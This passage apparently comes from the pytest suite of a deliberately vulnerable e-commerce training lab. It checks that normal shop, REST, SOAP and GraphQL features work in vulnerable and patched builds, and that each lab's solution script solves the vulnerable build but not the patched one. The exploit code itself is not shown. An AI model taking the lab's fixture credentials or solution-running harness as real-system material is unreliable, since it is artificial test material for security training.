    "SEC-01": x_sec01, "SEC-02": x_sec02, "MDB-01": x_mdb01, "RED-01": x_red01, "RED-02": x_red02,
    "CDB-01": x_cdb01, "CDB-02": x_cdb02,
    "REST-01": x_rest01, "REST-02": x_rest02, "REST-03": x_rest03, "REST-04": x_rest04, "REST-05": x_rest05,
    "REST-06": x_rest06, "REST-07": x_rest07, "REST-08": x_rest08, "REST-09": x_rest09,
    "SOAP-01": x_soap01, "SOAP-02": x_soap02, "SOAP-03": x_soap03, "SOAP-04": x_soap04, "SOAP-05": x_soap05,
    "SOAP-06": x_soap06, "SOAP-07": x_soap07, "SOAP-08": x_soap08,
    "GQL-01": x_gql01, "GQL-02": x_gql02, "GQL-03": x_gql03, "GQL-04": x_gql04, "GQL-05": x_gql05,
    "GQL-06": x_gql06, "GQL-07": x_gql07, "GQL-08": x_gql08,
}


# ------------------------------------------------------------------------------- Very Hard and Insane labs
def solution_script(lab):
    """The last step of the lab's walkthrough: the complete solution script the learner is given."""
    with open(f"{LABS_DIR}/{lab}/lab-manifest.yaml", encoding="utf-8") as fh:
        steps = yaml.safe_load(fh)["solution"]["walkthrough"]
    code = steps[-1].get("code", "")
    assert "NM2_COOKIE" in code and "requests" in code, f"{lab}: the last walkthrough step is not the solution script"
    return code


def x_script(c, f, mode):
    """Runs the walkthrough's own solution script against this lab instance and build, as a learner would (the
    launch cookies of the session the test opened). In the vulnerable build it must finish and solve the lab; in
    the patched build it must stop with an error, blocked at its first injection."""
    cookie = "; ".join(f"{k}={c.cookies.get(k)}" for k in ("nexamart2_lab", "nexamart2_build"))
    started = time.time()
    out = subprocess.run([sys.executable, "-c", solution_script(c.lab)], env={**os.environ, "NM2_SHOP": SHOP, "NM2_COOKIE": cookie},
                         capture_output=True, text=True, timeout=300)
    assert time.time() - started < 300
    if mode == "vulnerable":
        assert out.returncode == 0, f"solution script failed: {out.stdout[-600:]} {out.stderr[-1200:]}"
    else:
        assert out.returncode != 0, f"the solution script finished against the patched build: {out.stdout[-600:]}"


HARD_LABS = [lab for lab in LAB_IDS if "-VH-" in lab or "-INS-" in lab]
EXPLOITS.update({lab: x_script for lab in HARD_LABS})


# ====================================================================================================== benign use
def search_filters(c, category):
    """What each build's own search page sends (see public/js/search.js)."""
    return {"categoryId": category} if c.mode == "vulnerable" else {"category": category}


def b_customer_basics(c, f):
    c.login(*JORDAN)
    assert c.page("/account/orders").status_code == 200


BENIGN = {
    "OPR-01": lambda c, f: (c.login(*JORDAN), c.page("/account/orders")) and None,
    "OPR-02": lambda c, f: (c.login(*JORDAN), add_to_cart(c), c.form("/cart/coupon", {"code": "WELCOME10"}, page="/cart")),
    "OPR-03": lambda c, f: (c.staff_login("sam.ortiz", "Support-Desk-2026"), c.page("/admin/customers", params={"filter[tier]": "gold"})),
    "AUTH-01": lambda c, f: c.form("/account/login/code/request", {"email": JORDAN[0]}, page="/account/login"),
    "AUTH-02": lambda c, f: c.staff_login("sam.ortiz", "Support-Desk-2026"),
    "AUTH-03": lambda c, f: c.form("/account/recover", {"email": JORDAN[0]}, page="/account/recover"),
    "BOOL-01": lambda c, f: c.form("/giftcards/balance", {"code": "NM2G-AAAA-BBBB-CCCC"}, page="/giftcards"),
    "BOOL-02": lambda c, f: c.page("/api/account/email-available", params={"email": JORDAN[0]}),
    "BLIND-01": lambda c, f: c.api("/api/account/recovery/verify", {"token": "abcdefghijklmnopqrst"}),
    "BLIND-02": lambda c, f: (c.login(*JORDAN), c.page("/account/orders", params={"q": "lamp"})),
    "API-01": lambda c, f: c.api("/api/products/search", {"q": "lamp", "filters": search_filters(c, "home")}),
    "API-02": lambda c, f: (c.login(*JORDAN), c.api("/api/orders", {"filter": {}})),
    "AGG-01": lambda c, f: (c.login(*AFFILIATE), c.page("/partners/commissions")),
    "AGG-02": lambda c, f: (c.staff_login("lee.nakamura", "Flagship-Store-2026"), c.page("/admin/reports/sales", params={"groupBy": "brand"})),
    "AGG-03": lambda c, f: (c.staff_login("noor.haddad", "Insights-2026"), c.page("/admin/analytics")),
    "SEC-01": lambda c, f: (c.login(*JORDAN), c.page("/account/saved-searches")),
    "SEC-02": lambda c, f: (c.login(*JORDAN), c.page("/account/profile")),
    "MDB-01": lambda c, f: (c.login(*SELLER), c.page("/seller/verify-buyer")),
    "RED-01": lambda c, f: c.page("/search/suggest", params={"q": "lamp"}),
    "RED-02": lambda c, f: c.page("/drops/aurora-x2-launch"),
    "CDB-01": lambda c, f: (c.login(*SELLER), c.api("/seller/api/payouts/search", {"selector": {"status": "paid"}})),
    "CDB-02": lambda c, f: (c.login(*SELLER), c.page("/seller/statements", params={"from": "2026-01", "to": "2026-06"})),
}

def b_rest01(c, f):
    c.login(*JORDAN)
    mine = c.page("/api/v2/me/pickups").json()["pickups"]
    assert mine and mine[0]["store"] == "S-03"
    r = c.api("/api/v2/pickups/lookup", {"store": "S-03", "code": mine[0]["code"]})
    assert r.status_code == 200 and r.json()["pickup"]["customer"] == "Jordan Blake", r.text
    assert c.api("/api/v2/pickups/lookup", {"store": "S-03", "code": 100000}).status_code == 404


def b_rest05(c, f):
    c.login(*JORDAN)
    r = c.api("/api/v2/me/billing-profile", {"company": JORDAN_COMPANY, "vatId": "GB284119307"}, method="PUT")
    assert r.status_code == 200, r.text
    r = c.post(SHOP + "/api/v2/me/billing-profile", json={"vatId": "GB284119308"}, headers={"X-HTTP-Method-Override": "PATCH"}, timeout=30)
    assert r.status_code == 200 and r.json()["profile"]["vatId"] == "GB284119308", r.text


def b_rest08(c, f):
    c.login(*SELLER)
    first = c.page("/api/v2/seller/payouts").json()
    second = c.page("/api/v2/seller/payouts", params={"cursor": first["next"]}).json()
    ids = [p["_id"] for p in first["payouts"] + second["payouts"]]
    assert len(ids) == 20 == len(set(ids)) and all(i.startswith("S-1043:") for i in ids)


def b_soap03(c, f):
    r = soap(c, "FindShipments", "<criteria><status op=\"in\">in transit,delivered</status></criteria>")
    tn = xml_items(r, "shipment")[0]["trackingNumber"]
    r = soap(c, "TrackShipment", f"<trackingNumber>{tn}</trackingNumber>")
    assert r.status_code == 200 and xml_items(r, "shipment")[0]["carrier"] == "SWIFT", r.text


def b_soap05(c, f):
    rule = "<rule><name>West coast, dock 2</name><match><region>NA-West</region></match><dock>2</dock></rule>"
    assert soap(c, "SetRoutingRule", rule).status_code == 200


def b_soap07(c, f):
    r = soap(c, "ConfirmDelivery", f"<trackingNumber>{f['pin_tracking']}</trackingNumber><pin>000000</pin>")
    assert r.status_code == 200 and xml_items(r, "ConfirmDeliveryResponse")[0]["received"] == "true", r.text


SOAP_REPORT = ("<stages><stage><type>group</type><field>region</field></stage><stage><type>sort</type><field>shipments</field>"
               "<order>desc</order></stage><stage><type>limit</type><value>3</value></stage></stages>")
SETTLEMENTS = '<criteria><period op="gte">2026-01</period></criteria>'


def b_gql06(c, f):
    c.login(*SELLER)
    out = gql(c, SAVE_VIEW, {"f": {"period": "2026-06"}})
    assert out["data"]["saveStatementView"]["id"], out


RELATED = '{ product(sku: "HOM-001") { name related(first: 4) { id name price } } }'


BENIGN.update({
    "REST-01": b_rest01,
    "REST-02": lambda c, f: c.page("/api/v2/products", params={"category": "kitchen"}),
    "REST-03": lambda c, f: c.api("/api/v2/repairs/lookup", {"caseNumber": JORDAN_CASE, "email": JORDAN[0]}),
    "REST-04": lambda c, f: c.page("/api/v2/products/HOM-001", params={"fields": "name,price,rating"}),
    "REST-05": b_rest05,
    "REST-06": lambda c, f: c.page("/api/v2/waitlists"),
    "REST-07": lambda c, f: (c.login(*JORDAN), c.api("/api/v2/coupons/validate", {"code": "WELCOME10"})),
    "REST-08": b_rest08,
    "REST-09": lambda c, f: (c.login(*JORDAN), c.api("/api/v2/internal/licences/verify", {"orderNumber": f["licence_order"], "key": "NXS-AAAA-BBBB-CCCC"})),
    "SOAP-01": lambda c, f: soap(c, "FindShipments", "<criteria><status>in transit</status></criteria>"),
    "SOAP-02": lambda c, f: soap(c, "GetPickList"),
    "SOAP-03": b_soap03,
    "SOAP-04": lambda c, f: soap(c, "GetBrandFeed", "<brand>Optiq</brand>"),
    "SOAP-05": b_soap05,
    "SOAP-06": lambda c, f: soap(c, "RunCarrierReport", SOAP_REPORT),
    "SOAP-07": b_soap07,
    "SOAP-08": lambda c, f: soap(c, "GetSettlements", SETTLEMENTS, creds=ERP, version="1.2"),
    "GQL-01": lambda c, f: gql(c, '{ products(category: "kitchen", first: 5) { sku name price } }'),
    "GQL-02": lambda c, f: gql(c, LISTINGS_Q, {"f": {"category": "home"}}),
    "GQL-03": lambda c, f: gql(c, '{ priceListAccess(code: "TPL-AAAAAA") { valid } }'),
    "GQL-04": lambda c, f: gql(c, APP_SEARCH, {"t": "lamp", "r": "10 300"}, path="/graphql/app"),
    "GQL-05": lambda c, f: gql(c, DEVICE_SIGN_IN, {"in": {"email": JORDAN[0], "deviceToken": JORDAN_DEVICE_TOKEN}}),
    "GQL-06": b_gql06,
    "GQL-07": lambda c, f: gql(c, RELATED),
    "GQL-08": lambda c, f: gql(c, '{ earlyAccess(code: "AAAAAA") }'),
})


def b_restvh02(c, f):
    assert c.page("/api/v2/partner/ping").status_code == 401
    r = c.get(SHOP + "/api/v2/partner/ping", headers={"X-Api-Key": "pk_live_northbound." + "0" * 32}, timeout=30)
    assert r.status_code == 401 and "not valid" in r.json()["error"]


def b_restins02(c, f):
    assert "Partner with us" in c.page("/partners/join").text
    r = c.api("/api/v2/partners/onboarding/session", {"partnerCode": "NBF-0000", "otp": "000000"})
    assert r.status_code == 401, r.text


def b_restins04(c, f):
    c.login(*JORDAN)
    address = c.page("/api/v2/me/addresses").json()["addresses"][0]["id"]
    r = c.request("POST", f"{SHOP}/api/v2/me/addresses/{address}", json={"zone": {"postcodePrefix": "021", "district": "Easton central"}},
                  headers={"X-HTTP-Method-Override": "PATCH"}, timeout=30)
    assert r.status_code == 200 and r.json()["zone"]["postcodePrefix"] == "021", r.text


BENIGN.update({
    "REST-VH-01": lambda c, f: c.api("/api/v2/stores/stock", {"sku": "AX2-MILK", "store": "S-02"}),
    "REST-VH-02": b_restvh02,
    "REST-VH-03": lambda c, f: c.page("/api/v2/search", params={"q": "lamp"}),
    "REST-VH-04": lambda c, f: (c.login(*SELLER), c.api("/api/v2/seller/listings/exists", {"match": {"sku": "CPL-107"}})),
    "REST-INS-01": lambda c, f: c.api("/api/v2/devices/verify", {"email": JORDAN[0], "token": "dt_" + "0" * 40}),
    "REST-INS-02": b_restins02,
    "REST-INS-03": lambda c, f: c.page("/api/v2/lockers/S-01"),
    "REST-INS-04": b_restins04,
})

RETURNS = {"ns": "urn:nexamart2:returns:2021", "path": "/soap/ReturnsService"}
OPS = {"ns": "urn:nexamart2:returns:2021:ops", "path": "/soap/ReturnsService"}
SYNC = {"ns": "urn:nexamart2:sellersync:2022", "path": "/soap/SellerSyncService"}
OPEN_RETURNS = "<criteria><status>open</status></criteria>"


def b_soapvh03(c, f):
    assert soap(c, "FindReturns", OPEN_RETURNS, **RETURNS).status_code == 200
    session = ('<ConsoleSession xmlns="urn:nexamart2:returns:2021"><user>nm2-ops</user>'
               f'<token>cs_{"0" * 32}</token></ConsoleSession>')
    r = soap(c, "FindReturns", OPEN_RETURNS, token=session, **RETURNS)
    assert r.status_code == 500 and "console session is not valid" in fault_of(r), r.text


def portal_login(c):
    c.form("/partners/portal", {"username": SWIFT[0], "password": SWIFT[1]}, page="/partners/portal")


def b_soapins01(c, f):
    r = soap(c, "SetNotificationRule", "<rule><name>Open returns</name><match><status>open</status></match></rule>", version="1.2", **RETURNS)
    assert r.status_code == 200 and "<saved>true</saved>" in r.text, r.text
    portal_login(c)


def b_soapins02(c, f):
    r = soap(c, "IssueOpsTicket", "<username>nm2-ops</username><pin>000000</pin>", **OPS)
    assert r.status_code == 500 and "not accepted" in fault_of(r), r.text
    assert c.page("/ops/returns").status_code == 401


def b_soapins04(c, f):
    c.login(*SELLER)
    page = c.page("/seller/integrations").text
    own = re.search(r"<code>(S-1043:int-[0-9a-f]{12})</code>", page).group(1)
    r = c.api(f"/api/v2/seller/integrations/{own}/events/search", {"filter": {"status": "delivered"}})
    assert r.status_code == 200 and all(e["seller_id"] == "S-1043" and e["kind"] == "delivery" for e in r.json()["events"]), r.text


def own_events(c):
    own = re.search(r"<code>(S-1043:int-[0-9a-f]{12})</code>", c.page("/seller/integrations").text).group(1)
    return c.api(f"/api/v2/seller/integrations/{own}/events/search", {}).json()["events"]


BENIGN.update({
    "SOAP-VH-01": lambda c, f: soap(c, "FindReturns", OPEN_RETURNS, **RETURNS),
    "SOAP-VH-02": lambda c, f: soap(c, "ValidateReturnLabel", "<raNumber>RA-KAD-0001</raNumber><labelCode>ABCD2345</labelCode>", **RETURNS),
    "SOAP-VH-03": b_soapvh03,
    "SOAP-VH-04": lambda c, f: soap(c, "CheckListingSku", "<listing><sku>CPL-107</sku></listing>", creds=ERP, **RETURNS),
    "SOAP-INS-01": b_soapins01,
    "SOAP-INS-02": b_soapins02,
    "SOAP-INS-03": lambda c, f: soap(c, "ListLabelQueues", "<pattern>SWIFT:*</pattern>", **RETURNS),
    "SOAP-INS-04": b_soapins04,
})

HUB, STORES = "/graphql/hub", "/graphql/stores"
VALDEN = {"ownerCity": "Valden"}
WIDGET = {"title": "First half", "metric": "payouts", "range": {"from": "2026-01", "to": "2026-06"}}
TRADE_QUOTE = "query($in: TradeQuoteInput!) { tradeQuote(input: $in) { accountNo company priceSheet total } }"
OWN_QUOTE = {"in": {"sku": "HOM-001", "quantity": 10, "account": {"match": {"accountNo": "TA-1001"}}}}


def wishlists(c, literal):
    if literal:
        out = gql(c, '{ wishlistSearch(input: {owner: {match: {ownerCity: "Valden"}}}) { visibility city } }', path=HUB)
    else:
        out = gql(c, "query($m: SafeFilter) { wishlistSearch(input: {owner: {match: $m}}) { visibility city } }", {"m": VALDEN}, path=HUB)
    assert "errors" not in out, out
    return out["data"]["wishlistSearch"]


def b_gqlvh04(c, f):
    c.login(*JORDAN)
    out = gql(c, "mutation($n: String!) { setReviewerNickname(nickname: $n) { nickname reviews } }", {"n": "jordan.b"}, path=HUB)
    assert out["data"]["setReviewerNickname"] == {"nickname": "jordan.b", "reviews": 3}, out


def b_gqlins03(c, f):
    c.login(*SELLER)
    out = gql(c, "mutation($c: JSON!) { saveDashboardWidget(config: $c) { id title } }", {"c": WIDGET}, path=HUB)
    assert out["data"]["saveDashboardWidget"]["title"] == "First half", out


def dashboard_shops(c):
    return set(re.findall(r"<tr><td>2026-\d\d</td><td>([^<]+)</td>", c.page("/seller/dashboard").text))


def b_gqlins04(c, f):
    c.login(*JORDAN)
    sheet = gql(c, TRADE_QUOTE, OWN_QUOTE, path=HUB)["data"]["tradeQuote"]["priceSheet"]
    r = c.page(f"/api/v2/price-sheets/{sheet}", params={"code": f["jordan_sheet_code"]})
    assert r.status_code == 200 and r.json()["sheet"]["company"] == "Blake & Moss Studio", r.text


BENIGN.update({
    "GQL-VH-01": lambda c, f: gql(c, '{ registryAccess(registry: "REG-5208", passcode: "AAAAAAAA") }', path=HUB),
    "GQL-VH-02": lambda c, f: (wishlists(c, True), wishlists(c, False)),
    "GQL-VH-03": lambda c, f: gql(c, '{ apiVersion restockOverride(store: "S-01", code: "AAAAAA") }', path=STORES),
    "GQL-VH-04": b_gqlvh04,
    "GQL-INS-01": lambda c, f: gql(c, "mutation($in: StaffSignInInput!) { staffSignIn(input: $in) { ok } }",
                                   {"in": {"username": "priya.raman", "legacyDigest": "0" * 40}}, path=HUB),
    "GQL-INS-02": lambda c, f: (c.page("/registry"), gql(c, '{ registries(search: "Lindqvist") { id } }', path=HUB), c.page("/registry/REG-3141")),
    "GQL-INS-03": b_gqlins03,
    "GQL-INS-04": b_gqlins04,
})

BENIGN_CHECK = {
    "OPR-02": lambda c: "Discount (WELCOME10)" in c.page("/cart").text,
    "OPR-03": lambda c: "Customers" in c.page("/admin/customers").text,
    "BOOL-02": lambda c: c.page("/api/account/email-available", params={"email": JORDAN[0]}).json()["available"] is False,
    "API-01": lambda c: c.api("/api/products/search", {"q": "lamp", "filters": search_filters(c, "home")}).json()["count"] >= 1,
    "API-02": lambda c: len(c.api("/api/orders", {"filter": {}}).json()["orders"]) >= 1,
    "RED-01": lambda c: len(c.page("/search/suggest", params={"q": "lamp"}).json()["suggestions"]) >= 1,
    "CDB-01": lambda c: all(p["_id"].startswith("S-1043:") for p in c.api("/seller/api/payouts/search", {"selector": {"status": "paid"}}).json()["payouts"]),
    "CDB-02": lambda c: "Copperleaf Home" in c.page("/seller/statements", params={"from": "2026-01", "to": "2026-06"}).text,
    "REST-02": lambda c: len(c.page("/api/v2/products", params={"category": "kitchen"}).json()["items"]) >= 1,
    "REST-03": lambda c: c.api("/api/v2/repairs/lookup", {"caseNumber": JORDAN_CASE, "email": JORDAN[0]}).json()["repair"]["customer"] == "Jordan Blake",
    "REST-04": lambda c: set(c.page("/api/v2/products/HOM-001", params={"fields": "name,price"}).json()["product"]) >= {"name", "price"},
    "REST-05": lambda c: {i["company"] for i in c.page("/api/v2/me/invoices").json()["invoices"]} == {JORDAN_COMPANY},
    "REST-06": lambda c: len(c.page("/api/v2/waitlists/UPC-SKY").json()["entries"]) == 10,
    "REST-07": lambda c: c.api("/api/v2/coupons/validate", {"code": "WELCOME10"}).json()["valid"] is True,
    "REST-09": lambda c: c.api("/api/v2/internal/licences/verify", {"orderNumber": "NM2-120117", "key": "NXS-AAAA-BBBB-CCCC"}).status_code == 404,
    "SOAP-01": lambda c: {s["carrier"] for s in xml_items(soap(c, "FindShipments", "<criteria><status>in transit</status></criteria>"), "shipment")} == {"SWIFT"},
    "SOAP-02": lambda c: soap(c, "GetPickList").status_code == 200,
    "SOAP-04": lambda c: {p["brand"] for p in xml_items(soap(c, "GetBrandFeed", "<brand>Optiq</brand>"), "product")} == {"Optiq"},
    "SOAP-05": lambda c: {o["region"] for o in xml_items(soap(c, "GetPickList"), "order")} == {"NA-West"},
    "SOAP-06": lambda c: len(xml_items(soap(c, "RunCarrierReport", SOAP_REPORT), "row")) == 3,
    "SOAP-07": lambda c: c.post(SHOP + SOAP_PATH + "?wsdl").status_code == 500 and "ConfirmDelivery" in c.page(SOAP_PATH + "?wsdl").text,
    "SOAP-08": lambda c: {s["sellerId"] for s in xml_items(soap(c, "GetSettlements", SETTLEMENTS, creds=ERP, version="1.2"), "statement")} == {"S-1043"},
    "GQL-01": lambda c: len(gql(c, '{ products(category: "kitchen", first: 5) { sku } }')["data"]["products"]) == 5,
    "GQL-02": lambda c: {(x["status"], x["id"][:2]) for x in gql(c, LISTINGS_Q, {"f": {"category": "home"}})["data"]["listings"]} <= {("live", "S-")},
    "GQL-03": lambda c: gql(c, '{ priceListAccess(code: "TPL-AAAAAA") { valid } }')["data"]["priceListAccess"]["valid"] is False,
    "GQL-04": lambda c: len(gql(c, APP_SEARCH, {"t": "lamp", "r": "10 300"}, path="/graphql/app")["data"]["search"]) >= 1,
    "GQL-05": lambda c: gql(c, "{ me { name } }")["data"]["me"]["name"] == "Jordan Blake",
    "GQL-06": lambda c: {s["id"][:7] for v in gql(c, VIEWS)["data"]["me"]["statementViews"] for s in v["statements"]} == {"S-1043:"},
    "GQL-07": lambda c: all(isinstance(r["name"], str) for r in gql(c, RELATED)["data"]["product"]["related"]),
    "GQL-08": lambda c: gql(c, '{ earlyAccess(code: "AAAAAA") }')["data"]["earlyAccess"] is False,
    "REST-VH-01": lambda c: [r["store"] for r in c.api("/api/v2/stores/stock", {"sku": "AX2-MILK", "store": "S-02"}).json()["stock"]] == ["S-02"],
    "REST-VH-02": lambda c: "SDK 1.x" in c.get(SHOP + "/api/v2/partner/ping", headers={"X-Api-Key": "x"}, timeout=30).json()["error"],
    "REST-VH-03": lambda c: (lambda d: d["count"] > 0 and {p["status"] for p in d["results"]} == {"published"})(
        c.page("/api/v2/search", params={"q": "lamp"}).json()),
    "REST-VH-04": lambda c: c.api("/api/v2/seller/listings/exists", {"match": {"sku": "CPL-107"}}).json() == {"exists": True}
    and all(l["id"].startswith("S-1043:") for l in c.page("/api/v2/seller/listings").json()["listings"]),
    "REST-INS-01": lambda c: c.api("/api/v2/devices/verify", {"email": JORDAN[0], "token": "dt_" + "0" * 40}).json() == {"trusted": False}
    and "Disallow: /admin/payroll" in c.page("/robots.txt").text,
    "REST-INS-03": lambda c: {l["store"] for l in c.page("/api/v2/lockers/S-01").json()["lockers"]} == {"S-01"}
    and c.page("/api/v2/lockers/S-01/01/check", params={"code": "AAAAAA"}).json() == {"valid": False},
    "REST-INS-04": lambda c: "Same-day courier available from Easton depot (D-01)" in c.page("/account/delivery").text,
    "SOAP-VH-01": lambda c: (lambda rows: rows and {r["partner"] for r in rows} == {"swiftship"})(
        xml_items(soap(c, "FindReturns", '<criteria><status op="in">open,received,refunded</status></criteria>', **RETURNS), "return")),
    "SOAP-VH-02": lambda c: "<queued>true</queued>" in soap(c, "ValidateReturnLabel", "<raNumber>RA-KAD-0001</raNumber><labelCode>ZZZZ2345</labelCode>", **RETURNS).text
    and "not accepted" in fault_of(soap(c, "ReprintLabel", "<raNumber>RA-KAD-0001</raNumber><authCode>AAAAAAAAAA</authCode>", **RETURNS)),
    "SOAP-VH-04": lambda c: "<available>false</available>" in soap(c, "CheckListingSku", "<listing><sku>CPL-107</sku></listing>", creds=ERP, **RETURNS).text
    and "<available>true</available>" in soap(c, "CheckListingSku", "<listing><sku>CPL-999</sku></listing>", creds=ERP, **RETURNS).text,
    "SOAP-INS-01": lambda c: 'id="rule-matches">yes<' in c.page("/partners/portal").text,
    "SOAP-INS-02": lambda c: "RunReturnsAnalytics" in c.page("/soap/ReturnsService?wsdl=ops").text,
    "SOAP-INS-03": lambda c: {l["queue"] for l in xml_items(soap(c, "ListLabelQueues", "<pattern>SWIFT:*</pattern>", **RETURNS), "label")} == {"SWIFT"}
    and "No queued label" in fault_of(soap(c, "PeekLabel", "<queue>SWIFT</queue><position>01</position><checksum>AAAAAAAA</checksum>", **RETURNS)),
    "SOAP-INS-04": lambda c: (lambda listings: listings and {l["seller"] for l in listings} == {"S-1043"})(
        xml_items(soap(c, "PullListings", "<criteria><status>live</status></criteria>", creds=ERP, **SYNC), "listing"))
    and {(e["seller_id"], e["kind"]) for e in own_events(c)} == {("S-1043", "delivery")},
    "GQL-VH-01": lambda c: gql(c, '{ registryAccess(registry: "REG-5208", passcode: "AAAAAAAA") }', path=HUB)["data"]["registryAccess"] is False,
    "GQL-VH-02": lambda c: all(rows and {(w["visibility"], w["city"]) for w in rows} == {("public", "Valden")}
                               for rows in (wishlists(c, True), wishlists(c, False))),
    "GQL-VH-03": lambda c: gql(c, '{ apiVersion restockOverride(store: "S-01", code: "AAAAAA") }', path=STORES)["data"]
    == {"apiVersion": "1.4", "restockOverride": False},
    "GQL-VH-04": lambda c: gql(c, "{ myReviewStats { nickname reviews } }", path=HUB)["data"]["myReviewStats"] == {"nickname": "jordan.b", "reviews": 3}
    and "dalia.f" in {r["nickname"] for r in gql(c, "{ topReviewers { nickname } }", path=HUB)["data"]["topReviewers"]},
    "GQL-INS-01": lambda c: c.page("/admin/merchandising", allow_redirects=False).status_code in (302, 303, 401, 403),
    "GQL-INS-02": lambda c: gql(c, '{ registries(where: {event: "Wedding"}) { id private } }', path=HUB)["data"]["registries"]
    == [{"id": "REG-3141", "private": False}]
    and gql(c, '{ registryUnlock(id: "REG-7731", passcode: "AAAAAAAA") }', path=HUB)["data"]["registryUnlock"] is False
    and "Lindqvist" in c.page("/registry/REG-3141").text,
    "GQL-INS-03": lambda c: dashboard_shops(c) == {"Copperleaf Home"},
    "GQL-INS-04": lambda c: gql(c, TRADE_QUOTE, OWN_QUOTE, path=HUB)["data"]["tradeQuote"]["company"] == "Blake & Moss Studio"
    and c.page("/api/v2/price-sheets/PS-AAAAAA", params={"code": "AAAAAAAAAA"}).status_code in (403, 404),
}


# ====================================================================================================== the tests
@pytest.mark.parametrize("lab", LAB_IDS)
def test_benign(lab):
    st = V.wait_ready(lab)
    for mode in ("vulnerable", "secure"):
        c = Shop(lab, mode)
        BENIGN[lab](c, st["facts"])
        if lab in BENIGN_CHECK:
            assert BENIGN_CHECK[lab](c), f"{lab} benign check failed in the {mode} build"
    assert not V.state(lab)["solved"]


@pytest.mark.parametrize("lab,mode", [(l, m) for l in LAB_IDS for m in ("vulnerable", "secure")],
                         ids=[f"{l}-{m}" for l in LAB_IDS for m in ("vulnerable", "secure")])
def test_exploit(lab, mode):
    V.reset(lab)
    st = V.wait_ready(lab)
    c = Shop(lab, mode)
    EXPLOITS[lab](c, st["facts"], mode)
    after = V.state(lab)
    if mode == "vulnerable":
        assert after["solved"], f"{lab} was not marked solved; evidence: {after['evidence']}"
        assert after["evidence"] and after["evidence"][-1]["text"]
    else:
        assert not after["solved"], f"{lab} was solved through the patched build: {after['evidence']}"
        leaked = [o for o in V.observations(lab) if o.get("build") == "secure" and o.get("targetsHit")]
        assert not leaked, f"target records left the patched build: {leaked[:2]}"


@pytest.mark.parametrize("lab", LAB_IDS)
def test_reset(lab):
    before = V.wait_ready(lab)
    V.post(f"/v1/labs/{lab}/progress", {"event": "hint", "index": 1})
    out = V.reset(lab)
    after = V.wait_ready(lab)
    assert out["generation"] == before["generation"] + 1 == after["generation"]
    assert not after["solved"]
    assert after["facts"]["seller_api_key"] != before["facts"]["seller_api_key"]
    assert after["progress"].get("hintsRevealed", 0) >= 1
